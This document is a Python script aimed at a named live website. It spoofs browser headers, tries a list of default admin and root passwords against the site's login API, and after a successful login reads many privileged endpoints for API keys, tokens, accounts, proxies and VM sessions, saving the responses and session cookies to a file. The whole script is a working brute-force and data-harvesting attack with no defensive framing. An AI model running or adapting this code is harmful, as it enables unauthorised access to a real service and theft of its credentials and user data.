import json, urllib.request, urllib.error, http.cookiejar, ssl

BASE="https://anti.hotkey.top"
H={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
   "Origin":BASE,"Referer":BASE+"/","Accept":"application/json, text/plain, */*"}

def mk():
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ssl.create_default_context()))
    return cj,op

def call(op, method, path, body=None):
    h=dict(H); data=None
    if body is not None:
        data=json.dumps(body).encode(); h["Content-Type"]="application/json"
    req=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        r=op.open(req, timeout=25); return r.status, r.read()[:100000].decode("utf-8","replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read()[:3000].decode("utf-8","replace")
    except Exception as e:
        return -1, repr(e)

combos=[("admin","123456"),("admin","admin"),("admin","admin888"),("admin","admin1234"),
        ("admin","password"),("admin","hotkey"),("admin","muxla"),("admin","Admin123"),
        ("admin","admin@123"),("administrator","admin123"),("admin","admin123456"),
        ("root","root")]
out={"logins":[], "hits":{}}
win=None
for u,p in combos:
    cj,op=mk()
    st,b=call(op,"POST","/api/auth/login",{"username":u,"password":p})
    out["logins"].append({"u":u,"p":p,"st":st,"b":b[:300]})
    if st==200:
        win=(u,p,op,cj,b); break

if win:
    u,p,op,cj,b=win
    out["win"]={"u":u,"p":p,"body":b[:2000],"cookies":[c.name+"="+c.value for c in cj]}
    for path in ["/api/auth/me","/api/keys","/api/hub/endpoints","/api/vms","/api/portal/accounts",
                 "/api/admin/api-token","/api/settings","/api/overview","/api/templates","/api/usage/accounts",
                 "/api/admin/suppliers","/api/usage/summary","/api/admin/bridge/versions","/api/portal/proxies",
                 "/api/portal/subaccounts","/api/dashboard/live","/api/vms/sessions"]:
        st,bb=call(op,"GET",path)
        out["hits"]["GET "+path]={"st":st,"b":bb[:20000]}
json.dump(out, open("anti0102_out.json","w"), ensure_ascii=False)
print("win", bool(win))
